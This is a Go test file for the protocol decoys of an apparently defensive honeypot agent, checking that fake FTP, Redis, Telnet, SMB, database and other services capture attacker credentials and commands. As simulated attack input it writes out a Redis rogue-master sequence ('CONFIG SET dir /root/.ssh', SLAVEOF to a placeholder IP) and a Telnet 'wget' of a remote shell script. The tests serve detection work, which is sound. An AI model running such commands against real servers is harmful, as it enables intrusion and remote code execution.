package listener

import (
	"bufio"
	"bytes"
	"encoding/binary"
	"encoding/hex"
	"io"
	"net"
	"strings"
	"testing"
	"time"

	"github.com/deceptionfield/deceptionfield/agent/internal/wire"
)

// protoEngine runs one protocol decoy on loopback with the manager's newest
// detail and the given capture level.
func protoEngine(t *testing.T, protocol, level string) (string, *recorder) {
	t.Helper()
	m := &wire.Manifest{SchemaVersion: 1, Assets: map[string]string{},
		Listeners: []wire.Listener{{ID: "decoy", Protocol: protocol, Port: intPtr(0)}}}
	e, rec := start(t, m, 1, func(e *Engine) { e.SetDetail(true); e.SetCapture(2, level) })
	return e.addr("decoy"), rec
}

func dial(t *testing.T, addr string) net.Conn {
	t.Helper()
	c, err := net.DialTimeout("tcp", addr, 2*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	c.SetDeadline(time.Now().Add(5 * time.Second))
	return c
}

func TestFTPRefusesAndSendsNoCleartextWithoutResearch(t *testing.T) {
	addr, rec := protoEngine(t, "ftp", "standard")
	got := exchange(t, addr, "USER admin\r\nPASS Hunter2!\r\nQUIT\r\n")
	if !strings.Contains(got, "530 Login incorrect.") {
		t.Fatalf("reply %q", got)
	}
	ev := rec.next(t)
	c := ev.Detail.Credential
	if ev.Detail.V != 2 || c.Method != "ftp" || c.Username != "admin" || c.Password != nil || *c.PasswordLength != 8 {
		t.Fatalf("detail %+v credential %+v", ev.Detail, c)
	}
	if c.Shape.Mask != "Ulllllds" || c.Shape.Classes != "Ulds" {
		t.Fatalf("shape %+v", c.Shape)
	}
	if ev.Detail.Stream.Excerpt != "" || ev.Detail.Stream.Hex != "" || ev.Detail.Session != nil {
		t.Fatalf("a protocol decoy keeps no bytes: %+v", ev.Detail.Stream)
	}
}

func TestFTPResearchSendsTheCleartextAndTheFilesAskedFor(t *testing.T) {
	addr, rec := protoEngine(t, "ftp", "research")
	got := exchange(t, addr, "USER admin\r\nPASS Hunter2!\r\nRETR backup.tar.gz\r\nQUIT\r\n")
	if !strings.Contains(got, "230 Login successful.") || !strings.Contains(got, "425") {
		t.Fatalf("reply %q", got)
	}
	ev := rec.next(t)
	if p := ev.Detail.Credential.Password; p == nil || *p != "Hunter2!" {
		t.Fatalf("password %v", p)
	}
	s := ev.Detail.Session
	if s == nil || !s.LoggedIn || len(s.Files) != 1 || s.Files[0].Name != "backup.tar.gz" {
		t.Fatalf("session %+v", s)
	}
}

func TestOldManagerGetsVersionOneWithoutProtocolFields(t *testing.T) {
	d := &wire.Detail{V: 2, Stream: &wire.StreamDetail{BytesIn: 3, Facts: map[string]string{"a": "b"}, ToolFP: "0123456789abcdef"},
		Credential: protoCredential("ftp", "root", []byte("x")), Session: &wire.Session{Commands: []string{"id"}}}
	got := finish(d, 1, true)
	if got.V != 1 || got.Credential != nil || got.Session != nil || got.Stream.Facts != nil || got.Stream.ToolFP != "" {
		t.Fatalf("downgraded %+v", got)
	}
	h := &wire.Detail{V: 2, HTTP: &wire.HTTPDetail{}, Credential: protoCredential("form", "u", []byte("pw"))}
	if got := finish(h, 1, true); got.Credential == nil || got.Credential.Shape != nil || got.Credential.Password != nil {
		t.Fatalf("an HTTP sign-in keeps its version 1 form: %+v", got.Credential)
	}
}

func TestRedisResearchRecordsTheAttackAndRedactsAuth(t *testing.T) {
	addr, rec := protoEngine(t, "redis", "research")
	c := dial(t, addr)
	r := bufio.NewReader(c)
	for _, cmd := range []string{"*2\r\n$4\r\nAUTH\r\n$7\r\nsecret1\r\n", "CONFIG SET dir /root/.ssh\r\n",
		"*3\r\n$7\r\nSLAVEOF\r\n$12\r\n203.0.113.50\r\n$5\r\n21000\r\n"} {
		c.Write([]byte(cmd))
		if line, _ := r.ReadString('\n'); !strings.HasPrefix(line, "+OK") {
			t.Fatalf("%q answered %q", cmd, line)
		}
	}
	c.Close()
	ev := rec.next(t)
	s := ev.Detail.Session
	if s.Exploit != "redis-rogue-master" || s.URLs[0] != "redis://203.0.113.50:21000" || s.Commands[0] != "AUTH [redacted]" {
		t.Fatalf("session %+v", s)
	}
	if p := ev.Detail.Credential.Password; p == nil || *p != "secret1" {
		t.Fatalf("credential %+v", ev.Detail.Credential)
	}
}

func TestRedisStandardRefusesEverything(t *testing.T) {
	addr, rec := protoEngine(t, "redis", "standard")
	if got := exchange(t, addr, "PING\r\nQUIT\r\n"); !strings.HasPrefix(got, "-NOAUTH") {
		t.Fatalf("reply %q", got)
	}
	if ev := rec.next(t); ev.Detail.Session != nil || ev.Detail.Stream.Facts["commands"] != "PING,QUIT" {
		t.Fatalf("detail %+v", ev.Detail)
	}
}

func TestTelnetResearchShellRecordsCommandsAndURLs(t *testing.T) {
	addr, rec := protoEngine(t, "telnet", "research")
	got := exchange(t, addr, "root\r\ntoor\r\nid\r\nwget http://198.51.100.7/x.sh\r\nexit\r\n")
	if !strings.Contains(got, "uid=0(root)") || !strings.Contains(got, "logout") {
		t.Fatalf("reply %q", got)
	}
	ev := rec.next(t)
	s := ev.Detail.Session
	if len(s.Commands) != 3 || s.URLs[0] != "http://198.51.100.7/x.sh" || !s.LoggedIn {
		t.Fatalf("session %+v", s)
	}
}

func TestTelnetStandardRefusesThreeTimes(t *testing.T) {
	addr, rec := protoEngine(t, "telnet", "standard")
	got := exchange(t, addr, "a\r\nb\r\nc\r\nd\r\ne\r\nf\r\n")
	if strings.Count(got, "Login incorrect") != 3 {
		t.Fatalf("reply %q", got)
	}
	if ev := rec.next(t); ev.Detail.Credential.Username != "e" || ev.Detail.Session != nil {
		t.Fatalf("credential %+v", ev.Detail.Credential)
	}
}

func TestGitDeniesAndRecordsTheRepository(t *testing.T) {
	addr, rec := protoEngine(t, "git", "standard")
	req := "git-upload-pack /infra/secrets.git\x00host=git.corp\x00"
	got := exchange(t, addr, hex4(len(req)+4)+req)
	if !strings.Contains(got, "ERR access denied") {
		t.Fatalf("reply %q", got)
	}
	if f := rec.next(t).Detail.Stream.Facts; f["repository"] != "/infra/secrets.git" || f["host"] != "git.corp" {
		t.Fatalf("facts %v", f)
	}
}

func hex4(n int) string {
	return hex.EncodeToString([]byte{byte(n >> 8), byte(n)})
}

// ntlmNegotiate and ntlmAuthenticate are minimal client messages.
func ntlmNegotiate() []byte {
	m := append([]byte{}, ntlmSignature...)
	m = binary.LittleEndian.AppendUint32(m, 1)
	return binary.LittleEndian.AppendUint32(m, 0xe2088297)
}

func ntlmAuthenticate(user, domain, host string, nt []byte) []byte {
	payload := [][]byte{nil, nt, utf16le(domain), utf16le(user), utf16le(host)}
	head := 72
	m := append([]byte{}, ntlmSignature...)
	m = binary.LittleEndian.AppendUint32(m, 3)
	offset := head
	var body []byte
	for _, p := range payload {
		m = binary.LittleEndian.AppendUint16(m, uint16(len(p)))
		m = binary.LittleEndian.AppendUint16(m, uint16(len(p)))
		m = binary.LittleEndian.AppendUint32(m, uint32(offset))
		offset += len(p)
		body = append(body, p...)
	}
	m = append(m, make([]byte, 8)...)                           // session key
	m = binary.LittleEndian.AppendUint32(m, 0x02000001|ntlmESS) // unicode, version
	m = append(m, 10, 0, 0x61, 0x4a, 0, 0, 0, 15)               // 10.0.19041
	return append(m, body...)
}

func smb2Request(command uint16, body []byte) []byte {
	h := make([]byte, 64)
	copy(h, smb2Magic)
	binary.LittleEndian.PutUint16(h[4:], 64)
	binary.LittleEndian.PutUint16(h[12:], command)
	msg := append(h, body...)
	n := len(msg)
	return append([]byte{0, byte(n >> 16), byte(n >> 8), byte(n)}, msg...)
}

func readSMB(t *testing.T, r io.Reader) []byte {
	t.Helper()
	head := make([]byte, 4)
	if _, err := io.ReadFull(r, head); err != nil {
		t.Fatal(err)
	}
	msg := make([]byte, int(head[1])<<16|int(head[2])<<8|int(head[3]))
	if _, err := io.ReadFull(r, msg); err != nil {
		t.Fatal(err)
	}
	return msg
}

func TestSMBRunsNTLMAndSendsTheResponseForTheManagerToTest(t *testing.T) {
	addr, rec := protoEngine(t, "smb", "standard")
	c := dial(t, addr)
	negotiate := make([]byte, 36)
	binary.LittleEndian.PutUint16(negotiate[0:], 36)
	binary.LittleEndian.PutUint16(negotiate[2:], 2)
	negotiate = binary.LittleEndian.AppendUint16(binary.LittleEndian.AppendUint16(negotiate, 0x0210), 0x0302)
	c.Write(smb2Request(smb2Negotiate, negotiate))
	if msg := readSMB(t, c); binary.LittleEndian.Uint16(msg[64+4:]) != 0x0302 {
		t.Fatalf("dialect %x", msg[64+4:64+6])
	}
	setup := func(blob []byte) []byte {
		b := make([]byte, 24)
		binary.LittleEndian.PutUint16(b[0:], 25)
		binary.LittleEndian.PutUint16(b[12:], 64+24)
		binary.LittleEndian.PutUint16(b[14:], uint16(len(blob)))
		return append(b, blob...)
	}
	c.Write(smb2Request(smb2SessionSetup, setup(ntlmNegotiate())))
	msg := readSMB(t, c)
	if binary.LittleEndian.Uint32(msg[8:]) != statusMoreProcessing {
		t.Fatalf("status %x", msg[8:12])
	}
	challenge := ntlmMessage(msg[64:], 2)
	if challenge == nil {
		t.Fatal("no CHALLENGE in the session setup response")
	}
	server := challenge[24:32]
	nt := bytes.Repeat([]byte{0xab}, 60)
	c.Write(smb2Request(smb2SessionSetup, setup(ntlmAuthenticate("alice", "CORP", "WS-17", nt))))
	if msg := readSMB(t, c); binary.LittleEndian.Uint32(msg[8:]) != statusLogonFailure {
		t.Fatalf("status %x", msg[8:12])
	}
	c.Close()
	cred := rec.next(t).Detail.Credential
	if cred.Username != "alice" || cred.Domain != "CORP" || cred.Workstation != "WS-17" || cred.Ntlm.Version != "v2" ||
		cred.Ntlm.OS != "10.0.19041" {
		t.Fatalf("credential %+v %+v", cred, cred.Ntlm)
	}
	if cred.Challenge.Scheme != "ntlmv2" || cred.Challenge.Challenge != hex.EncodeToString(server) ||
		cred.Challenge.Response != hex.EncodeToString(nt) || cred.Password != nil {
		t.Fatalf("challenge %+v", cred.Challenge)
	}
}

func TestLDAPAnswersTheRootDSEAndRefusesASimpleBind(t *testing.T) {
	addr, rec := protoEngine(t, "ldap", "standard")
	c := dial(t, addr)
	search := der(0x30, derInt(1), der(0x63, der(0x04, nil), []byte{0x0a, 1, 0}, []byte{0x0a, 1, 0}, derInt(0), derInt(0),
		[]byte{0x01, 1, 0}, der(0x87, []byte("objectClass")), der(0x30)))
	c.Write(search)
	got := make([]byte, 4096)
	n, _ := c.Read(got)
	if !bytes.Contains(got[:n], []byte("defaultNamingContext")) {
		t.Fatalf("rootDSE %q", got[:n])
	}
	bind := der(0x30, derInt(2), der(0x60, derInt(3), der(0x04, []byte("cn=admin,dc=corp")), der(0x80, []byte("Pa55word"))))
	c.Write(bind)
	io.ReadAll(c)
	ev := rec.next(t)
	cred := ev.Detail.Credential
	if cred.Method != "ldap-simple" || cred.Username != "cn=admin,dc=corp" || *cred.PasswordLength != 8 {
		t.Fatalf("credential %+v", cred)
	}
	if ev.Detail.Stream.Facts["operations"] != "search,bind" {
		t.Fatalf("facts %v", ev.Detail.Stream.Facts)
	}
}

func TestMSSQLReadsTheObfuscatedPassword(t *testing.T) {
	addr, rec := protoEngine(t, "mssql", "research")
	c := dial(t, addr)
	login := make([]byte, 94)
	fields := map[int]string{36: "WS-9", 40: "sa", 44: "S3cret!", 48: "sqlmap"}
	var data []byte
	for _, at := range []int{36, 40, 44, 48} {
		value := utf16le(fields[at])
		if at == 44 {
			for i, b := range value {
				b = b<<4 | b>>4
				value[i] = b ^ 0xa5
			}
		}
		binary.LittleEndian.PutUint16(login[at:], uint16(94+len(data)))
		binary.LittleEndian.PutUint16(login[at+2:], uint16(len(fields[at])))
		data = append(data, value...)
	}
	binary.LittleEndian.PutUint32(login[4:], 0x74000004)
	c.Write(tdsPacket(tdsLogin7, append(login, data...)))
	io.ReadAll(c)
	cred := rec.next(t).Detail.Credential
	if cred.Username != "sa" || cred.Password == nil || *cred.Password != "S3cret!" || cred.ClientName != "sqlmap" ||
		cred.Workstation != "WS-9" {
		t.Fatalf("credential %+v", cred)
	}
}

func TestMySQLSendsTheScrambleAndTheClient(t *testing.T) {
	addr, rec := protoEngine(t, "mysql", "standard")
	c := dial(t, addr)
	r := bufio.NewReader(c)
	head := make([]byte, 4)
	io.ReadFull(r, head)
	greeting := make([]byte, int(head[0])|int(head[1])<<8)
	io.ReadFull(r, greeting)
	resp := binary.LittleEndian.AppendUint32(nil, 0x000aa285|1<<19)
	resp = append(resp, make([]byte, 28)...)
	resp = append(resp, "root\x00"...)
	resp = append(resp, 20)
	resp = append(resp, bytes.Repeat([]byte{7}, 20)...)
	resp = append(resp, "mysql_native_password\x00"...)
	c.Write(mysqlPacket(1, resp))
	io.ReadAll(r)
	cred := rec.next(t).Detail.Credential
	if cred.Username != "root" || cred.Challenge == nil || cred.Challenge.Scheme != "mysql-native" ||
		cred.Challenge.Response != hex.EncodeToString(bytes.Repeat([]byte{7}, 20)) {
		t.Fatalf("credential %+v", cred)
	}
}

func TestSNMPKeepsTheCommunityAndFoldsRepeats(t *testing.T) {
	addr, rec := protoEngine(t, "snmp", "research")
	c, err := net.Dial("udp", addr)
	if err != nil {
		t.Fatal(err)
	}
	oid := []byte{0x2b, 6, 1, 2, 1, 1, 1, 0}
	get := der(0x30, derInt(1), der(0x04, []byte("private")), der(0xa0, derInt(7), derInt(0), derInt(0),
		der(0x30, der(0x30, der(0x06, oid), []byte{5, 0}))))
	c.Write(get)
	c.Write(get)
	ev := rec.next(t)
	if p := ev.Detail.Credential.Password; p == nil || *p != "private" || ev.Detail.Stream.Facts["oids"] != "1.3.6.1.2.1.1.1.0" {
		t.Fatalf("detail %+v %+v", ev.Detail.Credential, ev.Detail.Stream.Facts)
	}
	time.Sleep(200 * time.Millisecond)
	if rec.count() != 1 {
		t.Fatalf("a repeat within the fold made %d events", rec.count())
	}
}

func TestVNCSendsTheChallengeResponse(t *testing.T) {
	addr, rec := protoEngine(t, "vnc", "standard")
	c := dial(t, addr)
	io.ReadFull(c, make([]byte, 12))
	c.Write([]byte("RFB 003.008\n"))
	io.ReadFull(c, make([]byte, 2))
	c.Write([]byte{2})
	challenge := make([]byte, 16)
	io.ReadFull(c, challenge)
	c.Write(bytes.Repeat([]byte{9}, 16))
	io.ReadAll(c)
	cred := rec.next(t).Detail.Credential
	if cred.Challenge.Scheme != "vnc" || cred.Challenge.Challenge != hex.EncodeToString(challenge) {
		t.Fatalf("credential %+v", cred)
	}
}

func TestRDPWithoutNLAIsToldItIsRequired(t *testing.T) {
	addr, rec := protoEngine(t, "rdp", "standard")
	cookie := "Cookie: mstshash=administr\r\n"
	x224 := append([]byte{byte(6 + len(cookie) + 8), 0xe0, 0, 0, 0, 0, 0}, cookie...)
	x224 = append(x224, 1, 0, 8, 0, 1, 0, 0, 0) // TLS only
	got := exchange(t, addr, string(tpkt(x224)))
	if len(got) < 19 || got[11] != 3 || got[15] != 5 {
		t.Fatalf("reply %x", got)
	}
	cred := rec.next(t).Detail.Credential
	if cred.Method != "rdp-cookie" || cred.Username != "administr" {
		t.Fatalf("credential %+v", cred)
	}
}
